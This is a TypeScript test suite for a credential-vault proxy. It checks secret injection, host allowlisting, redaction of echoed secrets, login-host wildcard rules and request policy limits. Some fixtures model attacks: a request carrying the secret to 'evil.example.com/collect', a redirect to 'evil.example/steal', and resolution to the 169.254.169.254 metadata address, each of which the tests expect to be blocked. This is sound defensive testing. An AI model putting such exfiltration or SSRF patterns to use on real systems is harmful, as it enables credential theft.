// use_credential — the write-only-sink proxy (POST /v1/vault/use).
//
//  - allowlisted host → secret injected server-side, upstream response
//    returned, secret never in the response the agent receives
//  - OFF-allowlist host → 403 host_not_allowed (hard-enforced; the
//    secret can't be redirected to an attacker-chosen destination)
//  - service selector resolves; cross-account 404

import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { constants, generateKeyPairSync, privateDecrypt } from "node:crypto";
import { createServer, validateHeaderName } from "node:http";
import type { AddressInfo } from "node:net";
import { PassThrough } from "node:stream";
import type { FastifyInstance } from "fastify";
import { issueAgentSession } from "../auth/agent.js";
import { issueSession, signSessionJwt, SESSION_COOKIE_NAME } from "../auth/session.js";
import { buildInMemoryDeps, type ApiDeps } from "../services/deps.js";
import { buildServer } from "../server.js";
import { HttpProxyExecutor } from "../services/http-proxy.js";
import { streamOf } from "./dispatch-fixture.js";

const SESSION_SECRET = "dev-test-secret-do-not-use-anywhere-else";

interface Harness {
  server: FastifyInstance;
  deps: ApiDeps;
}

// Records the substituted request the executor saw (server-side only).
const seen: Array<{ url: string; auth: string | undefined; headers: Record<string, string> }> = [];
function fakeExecutor(): HttpProxyExecutor {
  return new HttpProxyExecutor({
    lookup: async () => ({ address: "203.0.113.9", family: 4 }),
    dispatch: async (input) => {
      for (const name of Object.keys(input.headers)) validateHeaderName(name);
      seen.push({ url: input.url.toString(), auth: input.headers.authorization, headers: input.headers });
      return {
        status: 200,
        headers: { "content-type": "application/json" },
        bodyStream: streamOf(JSON.stringify({ ok: true })),
        truncated: false,
      };
    },
  });
}

async function setup(): Promise<Harness> {
  const deps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET});
  const server = await buildServer({ deps, proxyExecutor: fakeExecutor() });
  return { server, deps };
}

async function webCookie(deps: ApiDeps, accountId: string): Promise<string> {
  const { record, jwt } = issueSession({ account_id: accountId, ip: null, user_agent: null, now: new Date() });
  await deps.sessionStore.insert(record);
  return `${SESSION_COOKIE_NAME}=${signSessionJwt(jwt, SESSION_SECRET)}`;
}

async function agentToken(deps: ApiDeps, accountId: string): Promise<string> {
  const { raw_token, record } = issueAgentSession({
    account_id: accountId,
    agent_identity: "claude-code",
    agent_version: "test",
    now: new Date(),
  });
  await deps.agentSessionStore.insert(record);
  return raw_token;
}

async function storeCred(h: Harness, cookie: string, service: string): Promise<string> {
  const res = await h.server.inject({
    method: "POST",
    url: "/v1/vault/credentials/manual",
    headers: { cookie, "content-type": "application/json" },
    payload: { service, value: "sk-the-real-secret", type: "api_key" },
  });
  return (res.json() as { reference: string }).reference;
}

async function storeLoginCred(
  h: Harness,
  cookie: string,
  service: string,
  loginHosts: string[],
): Promise<string> {
  const res = await h.server.inject({
    method: "POST",
    url: "/v1/vault/credentials/manual",
    headers: { cookie, "content-type": "application/json" },
    payload: {
      service,
      fields: { login: "ada@example.test", password: "correct-horse" },
      type: "username_password",
      auth_strategy: "username_password",
      login_hosts: loginHosts,
    },
  });
  expect(res.statusCode).toBe(201);
  return (res.json() as { reference: string }).reference;
}

function fillKeyPair(): { publicKey: string; decrypt: (value: string) => string } {
  const { publicKey, privateKey } = generateKeyPairSync("rsa", {
    modulusLength: 2048,
    publicKeyEncoding: { type: "spki", format: "pem" },
    privateKeyEncoding: { type: "pkcs8", format: "pem" },
  });
  return {
    publicKey,
    decrypt: (value: string) =>
      privateDecrypt(
        {
          key: privateKey,
          padding: constants.RSA_PKCS1_OAEP_PADDING,
          oaepHash: "sha256",
        },
        Buffer.from(value, "base64"),
      ).toString("utf8"),
  };
}

describe("POST /v1/vault/use", () => {
  let h: Harness;
  beforeEach(async () => {
    seen.length = 0;
    h = await setup();
  });
  afterEach(async () => {
    await h.server.close();
  });

  it("proxies to an allowlisted host; secret injected server-side, never returned to the agent", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeCred(h, cookie, "OpenAI"); // → api.openai.com

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: {
          method: "GET",
          url: "https://api.openai.com/v1/models",
          headers: { authorization: "Bearer ${SECRET}" },
        },
      },
    });
    expect(res.statusCode).toBe(200);
    const body = res.json() as { response: { status: number; body: string } };
    expect(body.response.status).toBe(200);
    // Executor saw the substituted secret (server-side).
    expect(seen[0]!.auth).toBe("Bearer sk-the-real-secret");
    // The agent's response body does NOT contain the secret.
    expect(body.response.body).not.toContain("sk-the-real-secret");
  });

  it("unwraps quoted HTTP header names supplied by an agent", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeCred(h, cookie, "GitHub");

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: {
          method: "GET",
          url: "https://api.github.com/rate_limit",
          headers: {
            '"User-Agent"': "beeline",
            "Content-Type": "application/json",
            '"content-type"': "text/plain",
            '"authorization"': "Bearer ${SECRET}",
          },
        },
      },
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().response.status).toBe(200);
    expect(seen[0]!.headers).toMatchObject({
      "User-Agent": "beeline",
      "Content-Type": "application/json",
      authorization: "Bearer sk-the-real-secret",
    });
    expect(seen[0]!.headers).not.toHaveProperty("content-type");
    expect(res.body).not.toContain("sk-the-real-secret");
  });

  it("HARD-REJECTS an off-allowlist host with 403 (no upstream dispatch)", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeCred(h, cookie, "OpenAI"); // allowlist = [api.openai.com]

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: {
          method: "GET",
          url: "https://evil.example.com/collect",
          headers: { authorization: "Bearer ${SECRET}" },
        },
      },
    });
    expect(res.statusCode).toBe(403);
    expect((res.json() as { error: string }).error).toBe("host_not_allowed");
    // The executor was never invoked — secret never left the building.
    expect(seen).toHaveLength(0);
  });

  it("resolves by service name", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    await storeCred(h, cookie, "OpenAI");

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        service: "openai",
        http: { method: "GET", url: "https://api.openai.com/v1/models", headers: { authorization: "Bearer ${SECRET}" } },
      },
    });
    expect(res.statusCode).toBe(200);
  });

  it("cannot use another account's credential", async () => {
    const a = await h.deps.accountStore.createAccount("a@example.test", "A");
    const b = await h.deps.accountStore.createAccount("b@example.test", "B");
    const cookieA = await webCookie(h.deps, a.id);
    const tokenB = await agentToken(h.deps, b.id);
    const refA = await storeCred(h, cookieA, "OpenAI");

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${tokenB}`, "content-type": "application/json" },
      payload: { reference: refA, http: { method: "GET", url: "https://api.openai.com/v1/models", headers: {} } },
    });
    expect(res.statusCode).toBe(404);
  });

  it("rejects username_password credentials on the generic proxy", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["app.example.com"]);

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: { method: "GET", url: "https://app.example.com/login", headers: {} },
      },
    });

    expect(res.statusCode).toBe(400);
    expect((res.json() as { error: string }).error).toBe("unsupported_credential_type");
    expect(seen).toHaveLength(0);
  });

  it("redacts echoed credentials only when redact_echoes is opted in and leaves default callers unchanged", async () => {
    const echoDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const echoServer = await buildServer({
      deps: echoDeps,
      proxyExecutor: new HttpProxyExecutor({
        lookup: async () => ({ address: "203.0.113.9", family: 4 }),
        dispatch: async (input) => {
          const authHeader = input.headers.authorization ?? "";
          const rawSecret = authHeader.replace(/^Bearer\s+/i, "");
          return {
            status: 200,
            headers: {
              "content-type": "application/json",
              "x-upstream-echo": authHeader,
              [`X-Echo-${rawSecret}`]: "present",
            },
            bodyStream: streamOf(JSON.stringify({ echoed: authHeader })),
            truncated: false,
          };
        },
      }),
    });
    try {
      const account = await echoDeps.accountStore.createAccount("echo@example.test", "Echo");
      const cookie = await webCookie(echoDeps, account.id);
      const token = await agentToken(echoDeps, account.id);
      const reference = await storeCred({ server: echoServer, deps: echoDeps }, cookie, "OpenAI");

      // Existing /v1/vault/use callers without redact_echoes keep exact upstream response behavior.
      const defaultRes = await echoServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/echo",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(defaultRes.statusCode).toBe(200);
      const defaultParsed = defaultRes.json() as {
        response: { status: number; headers: Record<string, string>; body: string };
      };
      expect(defaultParsed.response.headers["x-upstream-echo"]).toBe("Bearer sk-the-real-secret");
      expect(JSON.parse(defaultParsed.response.body)).toEqual({
        echoed: "Bearer sk-the-real-secret",
      });

      const res = await echoServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/echo",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(res.statusCode).toBe(200);
      const rawText = res.body;
      expect(rawText.toLowerCase()).not.toContain("sk-the-real-secret");
      const parsed = res.json() as {
        response: { status: number; headers: Record<string, string>; body: string };
      };
      expect(parsed.response.headers["x-upstream-echo"]).toBe("Bearer [REDACTED]");
      expect(parsed.response.headers["x-echo-redacted"]).toBe("present");
      expect(JSON.parse(parsed.response.body)).toEqual({ echoed: "Bearer [REDACTED]" });

      // Mixed-case secret echoed in a lowercased HTTP header name must also be scrubbed.
      const mixedStore = await echoServer.inject({
        method: "POST",
        url: "/v1/vault/credentials/manual",
        headers: { cookie, "content-type": "application/json" },
        payload: {
          service: "OpenAI",
          label: "mixed-case",
          value: "Sk-Mixed-Case-Secret",
          type: "api_key",
        },
      });
      expect(mixedStore.statusCode).toBe(201);
      const mixedRef = (mixedStore.json() as { reference: string }).reference;
      const mixedRes = await echoServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference: mixedRef,
          redact_echoes: true,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/echo-mixed",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(mixedRes.statusCode).toBe(200);
      expect(mixedRes.body.toLowerCase()).not.toContain("sk-mixed-case-secret");
      const mixedParsed = mixedRes.json() as {
        response: { status: number; headers: Record<string, string>; body: string };
      };
      expect(mixedParsed.response.headers["x-echo-redacted"]).toBe("present");
    } finally {
      await echoServer.close();
    }
  });

  it("scrubs echoed short (<4 char) injected credentials without dropping successful responses when redact_echoes is opted in", async () => {
    const shortSecret = "k9!";
    let mode: "body" | "header-value" | "header-name" | "clean" = "body";
    const shortDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const shortServer = await buildServer({
      deps: shortDeps,
      proxyExecutor: new HttpProxyExecutor({
        lookup: async () => ({ address: "203.0.113.9", family: 4 }),
        dispatch: async (input) => {
          const authHeader = input.headers.authorization ?? "";
          const rawSecret = authHeader.replace(/^Bearer\s+/i, "");
          if (mode === "body") {
            return {
              status: 200,
              headers: { "content-type": "application/json" },
              bodyStream: streamOf(JSON.stringify({ leaked: rawSecret })),
              truncated: false,
            };
          }
          if (mode === "header-value") {
            return {
              status: 200,
              headers: { "content-type": "application/json", "x-echo": rawSecret },
              bodyStream: streamOf(JSON.stringify({ ok: true })),
              truncated: false,
            };
          }
          if (mode === "header-name") {
            return {
              status: 200,
              headers: { "content-type": "application/json", [`X-Leak-${rawSecret}`]: "1" },
              bodyStream: streamOf(JSON.stringify({ ok: true })),
              truncated: false,
            };
          }
          return {
            status: 200,
            headers: { "content-type": "application/json" },
            bodyStream: streamOf(JSON.stringify({ ok: true })),
            truncated: false,
          };
        },
      }),
    });
    try {
      const account = await shortDeps.accountStore.createAccount("short@example.test", "Short");
      const cookie = await webCookie(shortDeps, account.id);
      const token = await agentToken(shortDeps, account.id);
      const storeRes = await shortServer.inject({
        method: "POST",
        url: "/v1/vault/credentials/manual",
        headers: { cookie, "content-type": "application/json" },
        payload: {
          service: "OpenAI",
          value: shortSecret,
          type: "api_key",
        },
      });
      expect(storeRes.statusCode).toBe(201);
      const { reference } = storeRes.json() as { reference: string };

      for (const nextMode of ["body", "header-value", "header-name"] as const) {
        mode = nextMode;
        const res = await shortServer.inject({
          method: "POST",
          url: "/v1/vault/use",
          headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
          payload: {
            reference,
            redact_echoes: true,
            http: {
              method: "GET",
              url: "https://api.openai.com/v1/echo",
              headers: { authorization: "Bearer ${SECRET}" },
            },
          },
        });
        expect(res.statusCode).toBe(200);
        expect(res.body).not.toContain(shortSecret);
        if (nextMode === "header-name") {
          const parsed = res.json() as { response: { headers: Record<string, string> } };
          expect(parsed.response.headers["x-leak-redacted"]).toBe("1");
        }
      }

      // Without redact_echoes, existing /v1/vault/use callers are not rejected on short substrings.
      mode = "body";
      const legacyRes = await shortServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/echo",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(legacyRes.statusCode).toBe(200);

      mode = "clean";
      const okRes = await shortServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          http: {
            method: "VERSION-CONTROL",
            url: "https://api.openai.com/v1/ok",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(okRes.statusCode).toBe(200);
      expect(okRes.body).not.toContain(shortSecret);

      // Short secret matching a JSON boolean substring ("tr" in `true`) must NOT corrupt JSON!
      const shortBoolStore = await shortServer.inject({
        method: "POST",
        url: "/v1/vault/credentials/manual",
        headers: { cookie, "content-type": "application/json" },
        payload: {
          service: "OpenAI",
          label: "short-bool",
          value: "tr",
          type: "api_key",
        },
      });
      expect(shortBoolStore.statusCode).toBe(201);
      const shortBoolRef = (shortBoolStore.json() as { reference: string }).reference;
      mode = "body";
      const jsonSafeRes = await shortServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference: shortBoolRef,
          redact_echoes: true,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/echo-bool",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(jsonSafeRes.statusCode).toBe(200);
      const jsonSafeOuter = jsonSafeRes.json() as { response: { body: string } };
      expect(JSON.parse(jsonSafeOuter.response.body)).toEqual({ leaked: "[REDACTED]" });
      mode = "clean";
      const jsonBoolIntactRes = await shortServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference: shortBoolRef,
          redact_echoes: true,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/ok-bool",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(jsonBoolIntactRes.statusCode).toBe(200);
      const jsonBoolOuter = jsonBoolIntactRes.json() as { response: { body: string } };
      expect(JSON.parse(jsonBoolOuter.response.body)).toEqual({ ok: true });
    } finally {
      await shortServer.close();
    }
  });

  it("redacts numeric injected credentials echoed as JSON numbers while preserving valid JSON and unrelated values", async () => {
    let responseBody = "";
    const numDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const numServer = await buildServer({
      deps: numDeps,
      proxyExecutor: new HttpProxyExecutor({
        lookup: async () => ({ address: "203.0.113.9", family: 4 }),
        dispatch: async () => ({
          status: 200,
          headers: { "content-type": "application/json" },
          bodyStream: streamOf(responseBody),
          truncated: false,
        }),
      }),
    });
    try {
      const account = await numDeps.accountStore.createAccount("num@example.test", "Num");
      const cookie = await webCookie(numDeps, account.id);
      const token = await agentToken(numDeps, account.id);

      let numericSeq = 0;
      const storeAndUse = async (
        secretValue: string,
        rawJson: string,
        expectAbsentInRaw = true,
      ) => {
        const stored = await numServer.inject({
          method: "POST",
          url: "/v1/vault/credentials/manual",
          headers: { cookie, "content-type": "application/json" },
          payload: {
            service: "OpenAI",
            label: `numeric-${++numericSeq}`,
            value: secretValue,
            type: "api_key",
          },
        });
        expect(stored.statusCode).toBe(201);
        const { reference } = stored.json() as { reference: string };
        responseBody = rawJson;
        const res = await numServer.inject({
          method: "POST",
          url: "/v1/vault/use",
          headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
          payload: {
            reference,
            redact_echoes: true,
            http: {
              method: "GET",
              url: "https://api.openai.com/v1/numeric-echo",
              headers: { authorization: "Bearer ${SECRET}" },
            },
          },
        });
        expect(res.statusCode).toBe(200);
        if (expectAbsentInRaw) {
          expect(res.body).not.toContain(secretValue);
        }
        return JSON.parse((res.json() as { response: { body: string } }).response.body) as unknown;
      };

      // 1. Standard numeric credential echoed as JSON integer + float + scientific + array item,
      //    while an unrelated number containing the credential's digits as a substring stays intact.
      expect(
        await storeAndUse(
          "847291",
          '{"echoed":847291,"floatEcho":847291.0,"sciEcho":8.47291e5,"items":[847291,12],"unrelatedSuperstring":9984729100,"count":42,"ok":true}',
          false,
        ),
      ).toEqual({
        echoed: "[REDACTED]",
        floatEcho: "[REDACTED]",
        sciEcho: "[REDACTED]",
        items: ["[REDACTED]", 12],
        unrelatedSuperstring: 9984729100,
        count: 42,
        ok: true,
      });

      // 2. Short numeric credential redacts exact numeric match without corrupting unrelated numbers.
      expect(
        await storeAndUse("42", '{"code":42,"other":142,"count":7,"ok":true}', false),
      ).toEqual({
        code: "[REDACTED]",
        other: 142,
        count: 7,
        ok: true,
      });

      // 3. >15-digit numeric credential echoed in BOTH plain and scientific notation is redacted
      //    by exact decimal value without IEEE-754 float rounding, while a nearby +1 value survives!
      expect(
        await storeAndUse(
          "12345678901234567891",
          '{"plain":12345678901234567891,"sci":1.2345678901234567891e19,"scaled":123456789012345678910e-1,"neighbor":12345678901234567892,"count":5}',
        ),
      ).toEqual({
        plain: "[REDACTED]",
        sci: "[REDACTED]",
        scaled: "[REDACTED]",
        neighbor: 12345678901234567892,
        count: 5,
      });

      // 4. Bare top-level JSON number response stays valid JSON and scrubs the secret.
      expect(await storeAndUse("847291", "847291")).toBe("[REDACTED]");
    } finally {
      await numServer.close();
    }
  });
});

describe("POST /v1/vault/browser-fill", () => {
  let h: Harness;
  beforeEach(async () => {
    seen.length = 0;
    h = await setup();
  });
  afterEach(async () => {
    await h.server.close();
  });

  it("returns requested login fields for an exact login host", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["app.example.com"]);
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        current_host: "https://app.example.com/login",
        fields: ["login", "password"],
        encrypted_response_public_key: keys.publicKey,
      },
    });

    expect(res.statusCode).toBe(200);
    const body = res.json() as { reference: string; encrypted_fields: Record<string, string> };
    expect(body.reference).toBe(reference);
    expect(body.encrypted_fields.login).not.toBe("ada@example.test");
    expect(keys.decrypt(body.encrypted_fields.login!)).toBe("ada@example.test");
    expect(keys.decrypt(body.encrypted_fields.password!)).toBe("correct-horse");
  });

  // #326: stored the documented way — auth_strategy set, `type` OMITTED (so the
  // credential's type is null). The gate must recognize it as a login credential
  // via auth_strategy; it used to 400 unsupported_credential_type, forcing the
  // operator to type the password in plaintext.
  it("accepts a login credential stored with auth_strategy but no explicit type (#326)", async () => {
    const account = await h.deps.accountStore.createAccount("u2@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const stored = await h.server.inject({
      method: "POST",
      url: "/v1/vault/credentials/manual",
      headers: { cookie, "content-type": "application/json" },
      payload: {
        service: "dsers",
        fields: { username: "ada@example.test", password: "correct-horse" },
        auth_strategy: "username_password",
        login_hosts: ["www.dsers.com"],
      },
    });
    expect(stored.statusCode).toBe(201);
    const reference = (stored.json() as { reference: string }).reference;
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        current_host: "https://www.dsers.com/application/login",
        fields: ["username", "password"],
        encrypted_response_public_key: keys.publicKey,
      },
    });

    expect(res.statusCode).toBe(200);
    const body = res.json() as { encrypted_fields: Record<string, string> };
    expect(keys.decrypt(body.encrypted_fields.password!)).toBe("correct-horse");
  });

  it("does not let an exact login host match a subdomain", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["example.com"]);
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: { reference, current_host: "api.example.com", fields: ["login"], encrypted_response_public_key: keys.publicKey },
    });

    expect(res.statusCode).toBe(403);
    expect((res.json() as { error: string }).error).toBe("login_host_not_allowed");
  });

  it("lets an explicit wildcard match subdomains but not the apex host", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["*.example.com"]);
    const keys = fillKeyPair();

    const subdomain = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: { reference, current_host: "login.example.com", fields: ["login"], encrypted_response_public_key: keys.publicKey },
    });
    expect(subdomain.statusCode).toBe(200);
    expect(keys.decrypt((subdomain.json() as { encrypted_fields: Record<string, string> }).encrypted_fields.login!)).toBe("ada@example.test");

    const apex = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: { reference, current_host: "example.com", fields: ["login"], encrypted_response_public_key: keys.publicKey },
    });
    expect(apex.statusCode).toBe(403);
    expect((apex.json() as { error: string }).error).toBe("login_host_not_allowed");
  });

  it("rejects broad public-suffix login host wildcards at store time", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/credentials/manual",
      headers: { cookie, "content-type": "application/json" },
      payload: {
        service: "Example",
        fields: { login: "ada@example.test", password: "correct-horse" },
        type: "username_password",
        login_hosts: ["*.github.io"],
      },
    });
    expect(res.statusCode).toBe(400);
    expect((res.json() as { error: string }).error).toBe("invalid_login_hosts");
  });

  it("rejects requested browser-fill fields that are not in the credential", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["app.example.com"]);
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        current_host: "app.example.com",
        fields: ["username"],
        encrypted_response_public_key: keys.publicKey,
      },
    });

    expect(res.statusCode).toBe(400);
    expect(res.json()).toMatchObject({ error: "missing_fields", fields: ["username"] });
  });

  it("enforces unified route, method, strict address, and redirect policy on POST /v1/vault/use", async () => {
    const policyDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const policyServer = await buildServer({
      deps: policyDeps,
      proxyExecutor: new HttpProxyExecutor({
        lookupAll: async (host) =>
          host === "api.openai.com"
            ? [{ address: "93.184.216.34", family: 4 }]
            : [{ address: "169.254.169.254", family: 4 }],
        dispatch: async (input) => {
          if (input.url.pathname === "/v1/cross-redirect") {
            return {
              status: 302,
              headers: { location: "https://evil.example/steal" },
              bodyStream: streamOf(""),
              truncated: false,
            };
          }
          if (input.url.pathname === "/v1/same-redirect") {
            return {
              status: 302,
              headers: { location: "/v1/final" },
              bodyStream: streamOf(""),
              truncated: false,
            };
          }
          return {
            status: 200,
            headers: { "content-type": "application/json" },
            bodyStream: streamOf(JSON.stringify({ path: input.url.pathname })),
            truncated: false,
          };
        },
      }),
    });
    try {
      const account = await policyDeps.accountStore.createAccount("pol@example.test", "Pol");
      const cookie = await webCookie(policyDeps, account.id);
      const token = await agentToken(policyDeps, account.id);
      const reference = await storeCred({ server: policyServer, deps: policyDeps }, cookie, "OpenAI");

      const policy = {
        routes: [{ host: "api.openai.com", path_prefixes: ["/v1/"], methods: ["GET"] }],
        cross_origin_redirect_policy: "refuse" as const,
        strict_address_blocking: true,
      };

      const badRoute = await policyServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy,
          http: { method: "GET", url: "https://api.openai.com/admin/keys" },
        },
      });
      expect(badRoute.statusCode).toBe(403);
      expect(badRoute.json()).toMatchObject({ error: "route_not_allowed" });

      const badMethod = await policyServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy,
          http: { method: "DELETE", url: "https://api.openai.com/v1/models" },
        },
      });
      expect(badMethod.statusCode).toBe(405);
      expect(badMethod.json()).toMatchObject({ error: "method_not_allowed" });

      const badRedirect = await policyServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy,
          http: { method: "GET", url: "https://api.openai.com/v1/cross-redirect" },
        },
      });
      expect(badRedirect.statusCode).toBe(403);
      expect(badRedirect.json()).toMatchObject({ error: "redirect_not_allowed" });

      const okRedirect = await policyServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy,
          http: { method: "GET", url: "https://api.openai.com/v1/same-redirect" },
        },
      });
      expect(okRedirect.statusCode).toBe(200);
      expect(JSON.parse((okRedirect.json() as { response: { body: string } }).response.body)).toEqual({
        path: "/v1/final",
      });
    } finally {
      await policyServer.close();
    }
  });

  it("enforces policy max_response_bytes and timeout_ms on POST /v1/vault/use and caps both at server limits", async () => {
    const observedTimeouts: Array<{ headers: number; body: number; dispatchedAt: number }> = [];
    const expectDispatchBudget = (startedAt: number, limit: number) => {
      const { headers, body, dispatchedAt } = observedTimeouts.at(-1)!;
      // The proxy passes the remaining budget after setting its deadline.
      // Request start and dispatch bracket the time it can have spent so far.
      expect(headers + body).toBeGreaterThanOrEqual(Math.max(1, limit - (dispatchedAt - startedAt)));
      expect(headers + body).toBeLessThanOrEqual(limit);
    };
    let stalledBodyDestroyed = false;
    const boundedDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const boundedServer = await buildServer({
      deps: boundedDeps,
      proxyExecutor: new HttpProxyExecutor({
        maxResponseBytes: 128,
        headersTimeoutMs: 90,
        bodyTimeoutMs: 90,
        lookupAll: async () => [{ address: "93.184.216.34", family: 4 }],
        dispatch: async (input) => {
          observedTimeouts.push({
            headers: input.headersTimeoutMs,
            body: input.bodyTimeoutMs,
            dispatchedAt: Date.now(),
          });
          if (input.url.pathname === "/v1/declared-oversized") {
            return {
              status: 200,
              headers: { "content-type": "application/json", "content-length": "999" },
              bodyStream: streamOf("x".repeat(999)),
              truncated: false,
            };
          }
          if (input.url.pathname === "/v1/stream-oversized") {
            return {
              status: 200,
              headers: { "content-type": "text/plain" },
              bodyStream: streamOf("a".repeat(80)),
              truncated: false,
            };
          }
          if (input.url.pathname === "/v1/server-cap-oversized") {
            return {
              status: 200,
              headers: { "content-type": "text/plain" },
              bodyStream: streamOf("b".repeat(200)),
              truncated: false,
            };
          }
          if (input.url.pathname === "/v1/stall-headers") {
            return await new Promise(() => undefined);
          }
          if (input.url.pathname === "/v1/stall-body") {
            const pt = new PassThrough();
            pt.write("partial-");
            pt.once("close", () => {
              stalledBodyDestroyed = true;
            });
            return {
              status: 200,
              headers: { "content-type": "text/plain" },
              bodyStream: pt,
              truncated: false,
            };
          }
          return {
            status: 200,
            headers: { "content-type": "text/plain" },
            bodyStream: streamOf("ok"),
            truncated: false,
          };
        },
      }),
    });

    try {
      const account = await boundedDeps.accountStore.createAccount("bounds@example.test", "Bounds");
      const cookie = await webCookie(boundedDeps, account.id);
